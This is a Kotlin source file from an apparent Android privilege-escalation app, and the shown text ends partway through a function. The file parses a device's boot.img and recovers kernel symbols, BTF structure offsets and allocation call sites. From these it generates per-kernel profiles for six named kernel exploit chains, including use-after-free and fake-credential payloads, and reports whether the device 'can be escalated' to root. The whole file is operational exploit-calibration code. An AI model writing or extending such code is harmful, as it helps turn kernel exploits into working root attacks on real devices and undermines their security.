package com.extractkit.app

import android.app.Application
import android.content.ContentResolver
import android.content.Intent
import android.net.Uri
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.lifecycle.AndroidViewModel
import androidx.lifecycle.viewModelScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.io.File
import java.io.FileInputStream

/** 十六进制输入：空 / 非法都回退到 fallback（与旧版 num(EditText) 行为一致）。 */
/** 日志环形缓冲：超过 [max] 行就丢最旧的（纯函数，便于单测）。 */
internal fun ringAppend(lines: MutableList<String>, line: String, max: Int) {
    lines.add(line)
    while (lines.size > max) lines.removeAt(0)
}

/** 批量日志环形写入：一次 addAll + 一次截断，避免逐行 snapshot 写导致主线程掉帧。 */
internal fun ringAppendAll(lines: MutableList<String>, newLines: Sequence<String>, max: Int) {
    lines.addAll(newLines)
    while (lines.size > max) lines.removeAt(0)
}

/** 组 profile 的纯函数部分：不碰 Android，方便单测。 */
internal fun assembleProfile(
    release: String,
    syms: Map<String, Long>,
    off: Offsets,
    measured: ConfigGen.Measured,
    timerAbs: Long?,
    credAbs: Long?,
    timerFallback: Int,
): ConfigGen.Profile {
    val rel = if (release == "?" || release.isBlank()) ConfigGen.Baseline.release else release
    val need = ConfigGen.REQUIRED_SYMBOLS.mapNotNull { n -> syms[n]?.let { n to it } }.toMap()
    return ConfigGen.Profile(
        name = rel.take(48),
        prefix = rel,
        release = rel,
        symbols = need,
        offsets = off,
        measured = measured,
        timerLink = timerAbs ?: ((syms["do_timer_create"] ?: 0L) + timerFallback),
        credLink = credAbs ?: 0L,
        schedAnchors = ConfigGen.schedAnchorsFor(syms),
    )
}

internal fun parseHex(raw: String?, fallback: Int): Int {
    val text = raw?.trim().orEmpty()
    if (text.isEmpty()) return fallback
    return text.removePrefix("0x").removePrefix("0X").toIntOrNull(16) ?: fallback
}

/** 六条可用链的固定展示名：标定结果 chainRows 与空态 UI 共用，避免两处名单漂移。 */
internal val CHAIN_NAMES = listOf(
    "53361 AF_UNIX GC", "99235 tracefs", "99491 Wacom",
    "143204 OOO-queue", "98260 POSIX-timer", "99490 Wacom-write",
)

/** M6 两条链的适配范围说明，标定页常驻展示（9.702 动态 profile 联动）。 */
internal const val CHAIN_HINT =
    "98260 可按本机 boot 动态生成 profile（geea 等已修复内核除外）；99490 按 6.1/6.6/6.12 布局动态生成 profile"

/**
 * 标定页的全部逻辑：解析 boot.img → 出 offsets / 符号表 / call site → 组 profile → 存/分享/下发。
 *
 * 以前这些状态挂在 8 个 View 上（EditText/TextView/MaterialCardView），旋转一次就全丢；
 * 现在放在 ViewModel 里，界面只读状态。
 */
class CalibrationModel(app: Application) : AndroidViewModel(app) {

    var kernel by mutableStateOf("未解析"); private set
    var btfLabel by mutableStateOf("未解析"); private set
    var symsLabel by mutableStateOf("未解析"); private set
    /** EK-W1（CVE-2026-99491）那份 profile 的状态：这一份才决定 99491 能不能直接跑。 */
    var wacomLabel by mutableStateOf("未标定"); private set
    var wacomOk by mutableStateOf(false); private set
    /**
     * 9.688（用户 m11905「标定解析器也要更新 适配新的4个链路」）：143204 那份上游扁平 profile。
     * 这条是「现场造 profile 才能跑」的第二条链（第一条是 99491）；98260 自 9.702 起也改为现场动态生成。
     */
    var ek143204Label by mutableStateOf("未标定"); private set
    var ek143204Ok by mutableStateOf(false); private set
    /** M6 两条链的本机 profile 状态（98260 按本机 boot 动态生成 12 字段；99490 从 boot.img 现场生成 17 键）。 */
    var m698260Label by mutableStateOf("未标定"); private set
    var m698260Ok by mutableStateOf(false); private set
    var m699490Label by mutableStateOf("未标定"); private set
    var m699490Ok by mutableStateOf(false); private set
    /** 六条可用链的逐条结论：链路名 → 「✓ …」或「✗/未完成 …」。标定页列表直接读它。 */
    val chainRows = mutableStateListOf<Pair<String, String>>()
    var busy by mutableStateOf(false); private set
    var ready by mutableStateOf(false); private set
    var canSave by mutableStateOf(false); private set
    /** 标定结论：能不能直接提权，不能的原因是什么。 */
    var verdict by mutableStateOf<String?>(null); private set
    var verdictOk by mutableStateOf(false); private set
    var showAdvanced by mutableStateOf(false); private set

    var advTimer by mutableStateOf<String?>(null)
    var advCred by mutableStateOf<String?>(null)
    var advTask by mutableStateOf<String?>(null)
    var advTaskBytes by mutableStateOf<String?>(null)

    val logLines = mutableStateListOf<String>()
    var message by mutableStateOf<String?>(null)
    var shareIntent by mutableStateOf<Intent?>(null)

    private var offsets: Offsets? = null
    private var lastCall: CallSiteFinder.Result? = null
    private var btf: Btf? = null
    private var profile: ConfigGen.Profile? = null
    private var savedFile: File? = null
    private var syms: Map<String, Long> = emptyMap()
    private var release = "?"
    /** 99491 用的那份扁平 JSON；与上面 ConfigGen 那套 profile 是两码事。 */
    private var wacomJson: String? = null
    /** 99235 表外引擎用的本机 BTF 布局（25 字段 + cred 槽）；仅本次标定有效。 */
    private var ek99235Layout: Map<String, String>? = null

    private fun log(line: String) {
        line.lineSequence().forEach { l -> ringAppend(logLines, l, MAX_LINES) }
    }

    fun clearLog() {
        logLines.clear()
    }

    fun analyze(resolver: ContentResolver, uri: Uri) {
        if (busy) return
        busy = true
        ready = false
        canSave = false
        clearLog()
        offsets = null
        lastCall = null
        syms = emptyMap()
        release = "?"
        kernel = "未解析"
        btfLabel = "未解析"
        symsLabel = "未解析"
        wacomJson = null
        ek99235Layout = null
        wacomOk = false
        wacomLabel = "未标定"
        ek143204Ok = false
        ek143204Label = "未标定"
        m698260Ok = false
        m698260Label = "未标定"
        m699490Ok = false
        m699490Label = "未标定"
        chainRows.clear()
        showAdvanced = false
        verdict = null
        verdictOk = false
        btf = null
        ek99235Layout = null
        btfLabel = "未解析"

        viewModelScope.launch {
            // 六条链各自的结论，最后一次落到 chainRows。98260 不再是「门槛」。
            var c53361: String? = null
            var c99235: String? = null
            var c99491: String? = null
            var c143204: String? = null
            var c98260: String? = null
            var c99490m6: String? = null
            var legacyCallOk = true
            try {
                log("opening file...")
                var header = withContext(Dispatchers.IO) { readHeader(resolver, uri) }
                if (header == null || header.size < 64) {
                    fail("标定失败：读不到文件头")
                    return@launch
                }

                // 以前这里只会提示「请在电脑上 zstd -d」，现在直接就地解，用户只需要选文件。
                var unpacked: java.io.File? = null
                val outer = withContext(Dispatchers.IO) { BootImage.containerOf(header) }
                if (outer != null && ImageUnpack.canUnpack(outer)) {
                    log("外层是 " + outer + "，正在解压（大文件要几十秒）...")
                    unpacked = withContext(Dispatchers.IO) {
                        ImageUnpack.unpack(getApplication(), resolver, uri, outer) { msg -> log(msg) }
                    }
                    if (unpacked == null) {
                        fail("标定失败：" + BootImage.containerHint(outer))
                        return@launch
                    }
                    header = withContext(Dispatchers.IO) { readHeader(resolver, Uri.fromFile(unpacked)) }
                    if (header == null || header.size < 64) {
                        fail("标定失败：解压后读不到文件头")
                        return@launch
                    }
                    log("解压后认出 boot 头，继续解析")
                }
                val totalSize = withContext(Dispatchers.IO) {
                    if (unpacked != null) unpacked.length() else fileSize(resolver, uri)
                }
                val info = try {
                    BootImage.parseHeader(header, totalSize)
                } catch (e: BootImage.Unsupported) {
                    fail("标定失败：${e.message}")
                    return@launch
                }
                if (info == null) {
                    val box = BootImage.containerOf(header)
                    if (box != null) log("! 认出来了：外层是 " + box + "，不是 boot 头")
                    fail("标定失败：" + BootImage.containerHint(box ?: ""))
                    return@launch
                }
                log(
                    "boot 头: version=${if (info.headerVersion < 0) "raw Image" else info.headerVersion}" +
                        " kernel=${info.kernelSize / 1024 / 1024} MiB",
                )

                val image = withContext(Dispatchers.IO) {
                    readKernel(resolver, unpacked?.let { Uri.fromFile(it) } ?: uri, info)
                }
                if (image == null || image.isEmpty()) {
                    fail("标定失败：切不出 kernel 段")
                    return@launch
                }
                if (image.size.toLong() < info.kernelSize.toLong()) {
                    fail("标定失败：kernel 段只读到 " + image.size + " / " + info.kernelSize + " 字节")
                    return@launch
                }
                log("kernel segment: ${image.size / 1024 / 1024} MiB")
                // before kallsyms/BTF scanning; zstd is reported instead of silently failing.
                val inflated = withContext(Dispatchers.IO) { BootImage.inflateKernel(image) }
                val kern = inflated.first
                if (inflated.second != null) {
                    log("kernel is compressed (${inflated.second}) -> inflated ${kern.size / 1024 / 1024} MiB")
                    if (inflated.second!!.endsWith("(failed)")) {
                        log("! 这段 kernel 解不开（" + inflated.second + "）：请在电脑上把 boot.img 里的 kernel 抽出来、zstd -d 解开后再导入")
                    }
                }
                release = BootImage.kernelRelease(kern) ?: "?"
                if (release == "?" && inflated.second != null) {
                    log("! still no release string after inflating: this image may use a container we do not decode")
                }
                log("kernel: $release")
                kernel = if (release == "?" || release.isBlank()) "已解析（无版本串）" else release

                // ---- BTF
                log("looking for embedded BTF...")
                val btfBytes = withContext(Dispatchers.IO) { BootImage.extractBtf(kern) }
                if (btfBytes == null) {
                    log("! no BTF in image (may be stripped in this build)")
                } else {
                    log("BTF: ${btfBytes.size / 1024} KiB")
                    runCatching { Btf.parse(btfBytes) }.onSuccess { parsed ->
                        btf = parsed
                        ek99235Layout = EkProfileForge.structure99235(parsed)
                        if (ek99235Layout == null) {
                            c99235 = "缺 BTF 字段"
                            log("! 99235 BTF 布局不完整（需 task_struct/cred/trace_event_*/event_trigger_data/hist_trigger_data 等 25 字段）")
                        } else {
                            c99235 = "✓ 25 个 BTF 字段 + cred 槽"
                            log("✓ 99235 结构布局：25 个 BTF 字段 + cred 槽 0x400")
                        }
                        runCatching { ConfigGen.offsetsFromBtf(parsed) }.onSuccess { off ->
                            offsets = off
                            log(off.pretty())
                            btfLabel = "已解析"
                            val ts = parsed.sizeOf("task_struct")
                            val ki = parsed.sizeOf("k_itimer")
                            log(
                                "sizeof  task_struct=${ts?.let { "0x" + Integer.toHexString(it) } ?: "?"}" +
                                    "  k_itimer=${ki?.let { "0x" + Integer.toHexString(it) } ?: "?"}" +
                                    "（尺寸来自 BTF，换内核自动跟着变）",
                            )
                            if (off.credUid != 8) {
                                log("! cred.uid=${off.credUid}: payload assumes uid@8; build_fake_cred() needs matching change")
                            }
                        }.onFailure { log("! BTF struct missing: ${it.message}") }
                    }.onFailure { log("! BTF parse failed: ${it.message}") }
                }

                // ---- kallsyms
                log("scanning kallsyms (~5-20s)...")
                val found = withContext(Dispatchers.IO) {
                    KallsymsFinder.find(kern) { msg -> log(msg) }
                }
                if (found == null) {
                    log("! kallsyms not found")
                    log("  tried all three layouts: 6.4+ BASE_RELATIVE, 6.1/5.15 relative, 4.19/5.4 absolute"); 
                    log("  if the kernel segment is compressed in a way we do not decode (zstd), import a raw Image instead");
                    log("  if CONFIG_KALLSYMS=n or the tables were stripped, no layout can be recovered")
                    fail("标定失败：扫不到符号表（这版内核布局还没适配）")
                } else {
                    syms = found.symbols
                    symsLabel = "${syms.size} 个符号"
                    log("symbols=${syms.size} relative_base=0x${java.lang.Long.toHexString(found.relativeBase)}")
                    // 动态 BL 返址锚点（gdb3d 那批 6.1 的 skb +0x78 错，实测 +0x94）。
                    val (dynCred, dynSkb) = runCatching { Ek53361Gen.dynAnchors(kern, found.relativeBase, syms) }.getOrNull() ?: (null to null)
                    if (dynCred != null || dynSkb != null) {
                        log("✓ 53361 动态锚点: cred=" + (dynCred?.let { "0x" + java.lang.Long.toHexString(it) } ?: "固定") + " skb=" + (dynSkb?.let { "0x" + java.lang.Long.toHexString(it) } ?: "固定"))
                    }
                    val ekSyms = withContext(Dispatchers.IO) {
                        runCatching { EkSymsStore.save(getApplication(), release, syms, dynCred, dynSkb, found.ambiguousNames, ek99235Layout) }.getOrNull()
                    }
                    if (ekSyms == null) {
                        c53361 = "符号表没存下（只能用内置 ksyms）"
                        log("! ek-syms: 本机符号表没存下，53361 只能用 apk 内置 ksyms")
                    } else {
                        c53361 = "✓ " + syms.size + " 个符号" +
                            (if (dynCred != null || dynSkb != null) " + 动态锚点" else "（锚点固定）")
                        log("✓ ek-syms: " + syms.size + " names, " + ekSyms.length() + " B -> 53361 bindko；99235 BTF 布局=" + if (ek99235Layout == null) "缺失（表外 99235 拒跑）" else "26 项已保存")
                    }
                    if (offsets == null) {
                        log("no BTF in image; mining struct offsets from instructions...")
                        runCatching { ConfigGen.offsetsFromCode(kern, syms, found.relativeBase) }
                            .onSuccess { off ->
                                if (off == null) {
                                    log("! not mined from instructions either (init_posix_timers / cred_init / fork_init / exit_creds)")
                                } else {
                                    offsets = off
                                    log(off.pretty())
                                    log("(source: kmem_cache_create sizeof arg + exit_creds STR XZR)")
                                }
                            }
                            .onFailure { log("! instruction parse failed: ${it.message}") }
                    }
                    val missing = ConfigGen.REQUIRED_SYMBOLS.filter { (syms[it] ?: 0L) == 0L }
                    runCatching { CallSiteFinder.find(kern, syms, found.relativeBase) }
                        .getOrNull()
                        ?.let { cs ->
                            lastCall = cs
                            advTimer = "0x" + Integer.toHexString(cs.timerOffset)
                            advCred = "0x" + Integer.toHexString(cs.credLow21)
                            advTask = "0x" + Integer.toHexString(cs.taskLow21)
                            log("✓ call site derived (disasm bl kmem_cache_alloc*):")
                            cs.detail.forEach { log("   $it") }
                        }
                        ?: run {
                            // 以前这里直接 fail() 把整页判成「漏洞已修复」，结果新链一条都跑不到；
                            // 现在只降级成日志 + 置 legacyCallOk=false，真正缺锚点时 evaluate() 仍会拦。
                            showAdvanced = true
                            legacyCallOk = false
                            log("! 找不到 kmem_cache_alloc 调用点：只影响旧 device.cfg 那三个锚点，不影响下面六条链")
                        }

                    if (missing.isEmpty()) {
                        log("✓ all 7 required symbols present")
                        ConfigGen.REQUIRED_SYMBOLS.forEach { name ->
                            log("   ${name.padEnd(18)} 0x${java.lang.Long.toHexString(syms[name]!!)}")
                        }
                    } else {
                        log("! missing symbols: ${missing.joinToString()}")
                    }
                }

                // ---- EK-W1（CVE-2026-99491）的 profile：这条链的键跟上面那套完全无关，单独算一份
                buildWacomProfile(kern, found?.relativeBase ?: 0L)
                c99491 = if (wacomOk) "✓ " + wacomLabel else wacomLabel

                // ---- 143204：第五条链，同样只吃自己的扁平 JSON
                build143204Profile()
                if (ek143204Ok) c143204 = "✓ " + ek143204Label else c143204 = ek143204Label

                // ---- M6 两链：98260 按本机 boot 动态生成 12 字段 profile；99490 从本机 boot.img 生成 17 键 profile
                buildM6Profiles(kern, found?.relativeBase ?: 0L)
                c98260 = if (m698260Ok) "✓ " + m698260Label else m698260Label
                c99490m6 = if (m699490Ok) "✓ " + m699490Label else m699490Label

                // 解析完就把旧 device.cfg（98260 时代的格式）组装好，等用户点「保存 profile」
                if (offsets != null && syms.isNotEmpty()) {
                    val p = buildProfile()
                    profile = p
                    evaluate(p)
                    if (verdictOk && p != null && legacyCallOk) {
                        ready = true
                        canSave = true
                        log("· you may save the profile; same-kernel devices then skip calibration")
                        applyToSoftware()
                    }
                }

                // 98260 改为动态 profile 后，「这台能不能提权」不再由 task_struct / k_itimer 那套旧锚点定生死：
                // 六条链各自有结论，任一条拿到可用参数就算这台有得跑（9.688，用户 m11905）。
                chainRows.clear()
                chainRows.add(CHAIN_NAMES[0] to (c53361 ?: "未完成（缺符号表）"))
                chainRows.add(CHAIN_NAMES[1] to (c99235 ?: "未完成（缺 BTF）"))
                chainRows.add(CHAIN_NAMES[2] to c99491)
                chainRows.add(CHAIN_NAMES[3] to c143204)
                chainRows.add(CHAIN_NAMES[4] to c98260)
                chainRows.add(CHAIN_NAMES[5] to c99490m6)
                val chainOk = listOf(c53361, c99235, c99491, c143204, c98260, c99490m6).count { it?.startsWith("✓") == true }
                if (chainOk > 0) {
                    ready = true
                    canSave = true
                    if (!verdictOk) {
                        verdictOk = true
                        verdict = "✓ 本机有 " + chainOk + "/6 条链拿到了可用参数（98260/99490 可按本机 boot 动态生成；旧 device.cfg 不再是门槛）"
                    }
                } else if (verdict == null) {
                    fail("标定失败：六条链都没拿到可用参数（缺 BTF、缺符号表，或 KMI 不适配）")
                }
            } catch (t: Throwable) {
                if (t is kotlinx.coroutines.CancellationException) throw t
                fail("标定失败：" + (t.message ?: t.javaClass.simpleName))
            } finally {
                busy = false
            }
        }
    }

    private fun fileSize(resolver: ContentResolver, uri: Uri): Long = runCatching {
        resolver.openFileDescriptor(uri, "r")?.use { it.statSize } ?: -1L
    }.getOrDefault(-1L)

    /**
     * 99491 的 profile 与上面 ConfigGen 那套是两套东西：payload 要的是扁平 JSON、绝对符号地址、
     * cred 分配点低 21 位、cap 位图。算完直接落盘，提权时 ExtractEngine 会优先推这一份。
     */
    /**
     * 9.688（用户 m11905）：CVE-2026-143204 的本机 profile。
     *
     * 上游 uar 只吃它自己那套扁平 JSON（payload/src/ek143204/profile.c 里 PJ_NUM/PJ_STR 两张表），
     * 所以这里不是「再拼一份 cfg」：结构项全部用本机 BTF 现算，5 个符号从本机 kallsyms 取，
     * 常量项照上游写死，最后跑一遍 uar 自己的几何自检 —— 过了才落盘，运行期只认 release 全串相等。
     */
    private fun build143204Profile() {
        if (!EkProfileForge.supports143204(release)) {
            ek143204Label = if (release == "?" || release.isBlank()) "缺版本串" else "KMI 不适配"
            log("! 143204 skipped: 这条链只适配 5.15/6.1/6.6/6.12/6.18（39 位 VA + 整套 slide/heap 常量；5.15 与 6.x 的偏移都能从镜像现场推），本机是 $release")
            return
        }
        val parsed = btf
        if (parsed == null) {
            ek143204Label = "缺 BTF"
            log("! 143204 skipped: 要镜像内嵌 BTF 才算得出 sk_buff/cred/tcp_sock/binder_proc 几何")
            return
        }
        if (syms.isEmpty()) {
            ek143204Label = "缺符号表"
            log("! 143204 skipped: 本机 kallsyms 没扫出来")
            return
        }
        val missing = EkProfileForge.SYMS_143204.filter { (syms[it] ?: 0L) == 0L }
        if (missing.isNotEmpty()) {
            ek143204Label = "缺符号 " + missing.size + " 个"
            log("! 143204: 本机 kallsyms 缺 " + missing.joinToString() + "（上游 profile.c 这五个都是必填）")
            return
        }
        val (layout, why) = EkProfileForge.structure143204Detail(parsed)
        if (layout == null) {
            ek143204Label = "BTF 几何缺项"
            log("! 143204: " + (why ?: "布局算不出"))
            return
        }
        val json = EkProfileForge.forge143204(release, syms, layout)
        if (json == null) {
            ek143204Label = "拼 profile 失败"
            log("! 143204: 42 键拼装失败（缺项，或 uar 的几何自检没过）")
            return
        }
        val saved = Ek143204Store.save(getApplication(), release, json)
        if (saved == null) {
            ek143204Label = "已算完（存不下）"
            log("! 143204 profile built but could not be saved")
            return
        }
        ek143204Ok = true
        ek143204Label = "已解析（" + layout.size + " 项 / " + saved.length() + " B）"
        log("✓ 143204 profile: 38 数值 + 5 符号 + 4 字符串，几何自检通过，" + saved.length() + " B, saved")
        log("  uar 只在 uname().release == " + release + " 时加载它（上游 strcmp 整串，不做近似匹配）")
    }

    /**
     * M6 两链标定：98260 自 9.702 起随 [M6Calib.generate98260] 从本机符号 + 镜像 BL 返址动态生成 12 字段 profile（已修复内核如 geea 跳过）；
     * 99490 复用 [M6Calib]（与 analysis/symtool.py 同契约）从本机符号 + 镜像 BL 返址 + 同 KMI 模板生成 17 键。
     */
    private fun buildM6Profiles(image: ByteArray, relativeBase: Long) {
        val ctx = getApplication<Application>()
        m698260Label = M6Calib.supported98260(release)
        log("· " + m698260Label)
        if (!m698260Label.startsWith("✗")) {
            val (text98260, why98260) = M6Calib.generate98260(release, image, syms, relativeBase)
            if (text98260 == null) {
                m698260Label = why98260
                log("! 98260(M6): " + why98260)
            } else {
                val saved98260 = M6ProfileStore.save(ctx, ChainKind.EK98260, release, text98260)
                if (saved98260 == null) {
                    m698260Label = "已算完（存不下）"
                    log("! 98260(M6) profile built but could not be saved")
                } else {
                    m698260Ok = true
                    m698260Label = "已解析（12 字段 / " + saved98260.length() + " B）"
                    log("✓ 98260(M6) profile: " + why98260 + "，" + saved98260.length() + " B, saved")
                }
            }
        }
        // 99490 复合站点模板只作为兜底：M6Calib.generate99490 会按 6.1/6.6/6.12
        // 布局从本机符号 + 镜像 BL 返址现算大部分字段；只有无法现算的字段回退模板。
        val templateName = "99490.profile"
        val template = runCatching {
            ctx.assets.open(M6_ASSET + "/profiles/" + templateName).use { it.readBytes().toString(Charsets.UTF_8) }
        }.getOrNull()
        if (template == null) {
            m699490Label = "缺随包模板"
            log("✗ 99490(M6) skipped: apk 缺 $templateName（复合站点兜底模板缺失）")
            return
        }
        val (text, why) = M6Calib.generate99490(release, image, syms, relativeBase, template)
        if (text == null) {
            m699490Label = why
            log("! 99490(M6): " + why)
            return
        }
        val saved = M6ProfileStore.save(ctx, ChainKind.EK99490, release, text)
        if (saved == null) {
            m699490Label = "已算完（存不下）"
            log("! 99490(M6) profile built but could not be saved")
            return
        }
        m699490Ok = true
        m699490Label = "已解析（17 键 / " + saved.length() + " B）"
        log("✓ 99490(M6) profile: " + why + "，" + saved.length() + " B, saved")
    }
    private fun buildWacomProfile(image: ByteArray, relativeBase: Long) {
        val parsed = btf
        if (parsed == null || syms.isEmpty() || relativeBase == 0L) {
            log("! 99491 profile skipped: it needs embedded BTF plus kallsyms")
            wacomLabel = "缺 BTF 或符号表"
            return
        }
        val ctx = getApplication<Application>()
        val template = runCatching {
            ctx.assets.open(WACOM_TEMPLATE).use { it.readBytes().toString(Charsets.UTF_8) }
        }.getOrNull()
        if (template == null) {
            log("! 99491 profile skipped: asset " + WACOM_TEMPLATE + " missing")
            wacomLabel = "模板缺失"
            return
        }
        val page = runCatching {
            android.system.Os.sysconf(android.system.OsConstants._SC_PAGESIZE).toInt()
        }.getOrDefault(4096)
        val built = WacomCalib.build(template, release, page, image, relativeBase, syms, parsed)
        built.notes.forEach { log("· 99491: $it") }
        if (!built.ok) {
            built.problems.take(10).forEach { log("! 99491: $it") }
            log("! 99491 profile unusable: ${built.problems.size} problem(s)")
            wacomLabel = "不合格（${built.problems.size} 项）"
            return
        }
        val saved = WacomCalibStore.save(ctx, release, built.json)
        if (saved == null) {
            log("! 99491 profile built but could not be saved")
            wacomLabel = "已解析（存不下）"
            return
        }
        wacomJson = built.json
        wacomOk = true
        wacomLabel = "已解析（${built.derived} 项 / ${saved.length()} B）"
        log("✓ 99491 profile: ${built.derived} values derived, ${saved.length()} B, saved")
        log("  the chain will use it as long as uname().release == " + release)
        buildSymsTable()
    }

    /**
     * 9.404: --ksu 的第一步是 ko_syms_check()，表头 release 必须与 uname -r 全串相等，
     * 否则 ko_patch 报 syms_release、payload 在 UAF 之前就退出。内置表只有三条 build，
     * 所以标定时顺手用这台镜像的 kallsyms 现造一张，名字集合照家族挑模板。
     */
    private fun buildSymsTable() {
        val rel = release
        if (rel == "?" || rel.isBlank()) {
            log("! ko-syms skipped: no release string in this image")
            return
        }
        val ctx = getApplication<Application>()
        val fam = ReleaseMatrix.familyOf(rel)
        val asset = WacomSyms.templateAsset(fam)
        val template = runCatching {
            ctx.assets.open(asset).use { it.readBytes().toString(Charsets.UTF_8) }
        }.getOrNull()
        if (template == null) {
            log("! ko-syms template missing: assets/" + asset)
            return
        }
        val built = WacomSyms.build(template, rel, syms)
        if (built.symbols == 0) {
            log("! ko-syms: none of the " + asset.substringAfterLast('/') + " names exist in this kallsyms")
            return
        }
        if (built.missing.isNotEmpty()) {
            log(
                "· ko-syms: " + built.missing.size + " name(s) absent from this kallsyms: " +
                    built.missing.take(6).joinToString(",") +
                    (if (built.missing.size > 6) ",…" else ""),
            )
        }
        val saved = WacomCalibStore.saveSyms(ctx, rel, built.text)
        if (saved == null) {
            log("! ko-syms built but could not be saved")
            return
        }
        log("✓ ko-syms: " + built.symbols + " symbols (" + asset.substringAfterLast('/') + "), " + saved.length() + " B, saved")
    }

    private fun fail(msg: String) {
        verdict = msg
        verdictOk = false
        log("! $msg")
    }

    /**
     * 标定完必须回答一个问题：这台内核能不能直接提权。
     * 判据与真正跑链时 payload 的要求完全一致 —— 缺一样就当场说清楚，不要等用户点了「开始提权」才失败。
     */
    private fun evaluate(p: ConfigGen.Profile?) {
        if (p == null) {
            fail("标定失败：profile 组不出来")
            return
        }
        val missing = ConfigGen.CORE_SYMBOLS.filter { (p.symbols[it] ?: 0L) == 0L }
        if (missing.isNotEmpty()) {
            fail("标定失败：缺符号 " + missing.joinToString())
            return
        }
        val m2 = p.measured
        if (m2.timerSiteOffset == 0 || m2.credSiteLow21 == 0 || m2.taskAllocLow21 == 0) {
            fail("漏洞已修复或不支持：找不到 kmem_cache_alloc 调用点")
            return
        }
        if (m2.timerSiteOffset < 0 || m2.timerSiteOffset > 0x8000 ||
            m2.credSiteLow21 !in 0 until 0x200000 || m2.taskAllocLow21 !in 0 until 0x200000
        ) {
            fail("标定失败：call site 偏移越界（timer=0x${Integer.toHexString(m2.timerSiteOffset)}）")
            return
        }
        val blob = runCatching { ConfigGen.emitCfgBlob(p.symbols, p.offsets, m2, p.schedAnchors) }
            .getOrNull()?.takeIf { ConfigGen.cfgBlobValid(it) }
        if (blob == null) {
            fail("标定失败：cfg 未生成或未通过结构校验")
            return
        }
        val osVer = runCatching { System.getProperty("os.version").orEmpty() }.getOrDefault("")
        val same = osVer.isNotEmpty() && ConfigGen.sameKernel(osVer, p.release)
        verdictOk = true
        verdict = if (same) {
            "✓ 可提权：已生成 device.cfg（${blob.size} B），可以直接跑"
        } else {
            "⚠ 这份 boot.img 的内核是 " + p.release.take(30) +
                "…，与本机不同；同内核设备可导入后直接跑"
        }
    }

    private fun readHeader(resolver: ContentResolver, uri: Uri): ByteArray? = runCatching {
        resolver.openFileDescriptor(uri, "r")!!.use { pfd ->
            FileInputStream(pfd.fileDescriptor).use { input ->
                val head = ByteArray(4096)
                var read = 0
                while (read < head.size) {
                    val n = input.read(head, read, head.size - read)
                    if (n <= 0) break
                    read += n
                }
                head.copyOf(read)
            }
        }
    }.getOrNull()

    private fun readKernel(resolver: ContentResolver, uri: Uri, info: BootImage.Info): ByteArray? = runCatching {
        resolver.openFileDescriptor(uri, "r")!!.use { pfd ->
            FileInputStream(pfd.fileDescriptor).use { input ->
                BootImage.readKernel(input, info)
            }
        }
    }.getOrNull()

    /** 解析成功后自动执行：生成 device_config.h + device.cfg 存到 App 目录（9.688 起不再下发 —— device.cfg 的唯一消费者 ek98260 已下架）。 */
    private suspend fun applyToSoftware() {
        val off = offsets ?: return
        if (syms.isEmpty()) return
        // shell 读取与连接都可能长时间阻塞，全部放 IO；日志回调收集后回主线程统一写。
        val ioLogs = mutableListOf<String>()
        val ev = withContext(Dispatchers.IO) {
            val connected = Shell.connected()
            val events = if (connected) TraceEvents.read { ioLogs.add(it) } else null
            if (!connected) Shell.connect(getApplication()) { ioLogs.add(it) }
            events
        }
        ioLogs.forEach { log(it) }
        val btfTaskSize = btf?.sizeOf("task_struct")
        val measured = ConfigGen.Measured(
            // 9.7xx（G5-01）：这里原来在字段为空时回落到 6.6 基线的实测常量
            // （timer=0x94 / cred=0x38458 / task=0x1CB240）。那等于「反解失败就编一个数字」，
            // 会让 evaluate() 的三道非零门禁全部通过、UI 打出「✓ 可提权」，
            // 并把 6.6 的 call-site 写进 device.cfg 推给任意内核。缺值一律 0，让 evaluate 拦。
            timerSiteOffset = parseHex(advTimer, 0),
            credSiteLow21 = parseHex(advCred, 0),
            taskAllocLow21 = parseHex(advTask, 0),
            taskAllocBytes = btfTaskSize ?: parseHex(advTaskBytes, 0),
            evCacheAlloc = ev?.get(0) ?: 269,
            evCacheFree = ev?.get(1) ?: 272,
            evPageAlloc = ev?.get(2) ?: 275,
            evPageFree = ev?.get(3) ?: 273,
            evPcpuDrain = ev?.get(4) ?: 277,
        )
        if (btfTaskSize != null) log("task alloc size from BTF: 0x${Integer.toHexString(btfTaskSize)}")
        val header = runCatching {
            ConfigGen.emitHeader(release, syms, off, measured, "in-app", "in-app")
        }.getOrElse {
            log("! generation failed: ${it.message}")
            return
        }
        val ctx = getApplication<Application>()
        val dir = File(ctx.getExternalFilesDir(null) ?: ctx.filesDir, "config").apply { mkdirs() }
        File(dir, "device_config.h").writeText(header)

        val blob = runCatching { ConfigGen.emitCfgBlob(syms, off, measured, ConfigGen.schedAnchorsFor(syms)) }
            .getOrNull()?.takeIf { ConfigGen.cfgBlobValid(it) }
        if (blob == null) {
            log("! device.cfg 生成失败或未通过校验；未写盘、未下发")
            return
        }
        val cfgFile = ConfigGen.cfgFile(ctx)
        cfgFile.writeBytes(blob)
        log("device.cfg: ${blob.size} B → ${cfgFile.absolutePath}（只留在本机，不再下发）")
        // 会让人以为提权参数已经生效。这里只写盘、不再 Shell.pushFile，也不报成功。
        AppState.needsReprobe = true
        log("==== device_config.h （${header.length} B）====")
        ringAppendAll(logLines, header.lineSequence(), MAX_LINES)
        message = "已标定：$release（device_config.h / device.cfg 在 App 目录）"
    }

    /** 用当前解析结果组装一个可保存/分享的 profile。 */
    fun buildProfile(): ConfigGen.Profile? {
        val off = offsets ?: return null
        if (syms.isEmpty()) return null
        val rel = if (release == "?" || release.isBlank()) ConfigGen.Baseline.release else release
        val ev = if (Shell.connected()) TraceEvents.read { } else null
        val measured = ConfigGen.Measured(
            // 9.7xx（G5-01）：这里原来在字段为空时回落到 6.6 基线的实测常量
            // （timer=0x94 / cred=0x38458 / task=0x1CB240）。那等于「反解失败就编一个数字」，
            // 会让 evaluate() 的三道非零门禁全部通过、UI 打出「✓ 可提权」，
            // 并把 6.6 的 call-site 写进 device.cfg 推给任意内核。缺值一律 0，让 evaluate 拦。
            timerSiteOffset = parseHex(advTimer, 0),
            credSiteLow21 = parseHex(advCred, 0),
            taskAllocLow21 = parseHex(advTask, 0),
            taskAllocBytes = btf?.sizeOf("task_struct") ?: parseHex(advTaskBytes, 0),
            credReq = off.credSize,
            credAlloc = ConfigGen.credSlabObjectBytes(off.credSize),
            evCacheAlloc = ev?.get(0) ?: 269,
            evCacheFree = ev?.get(1) ?: 272,
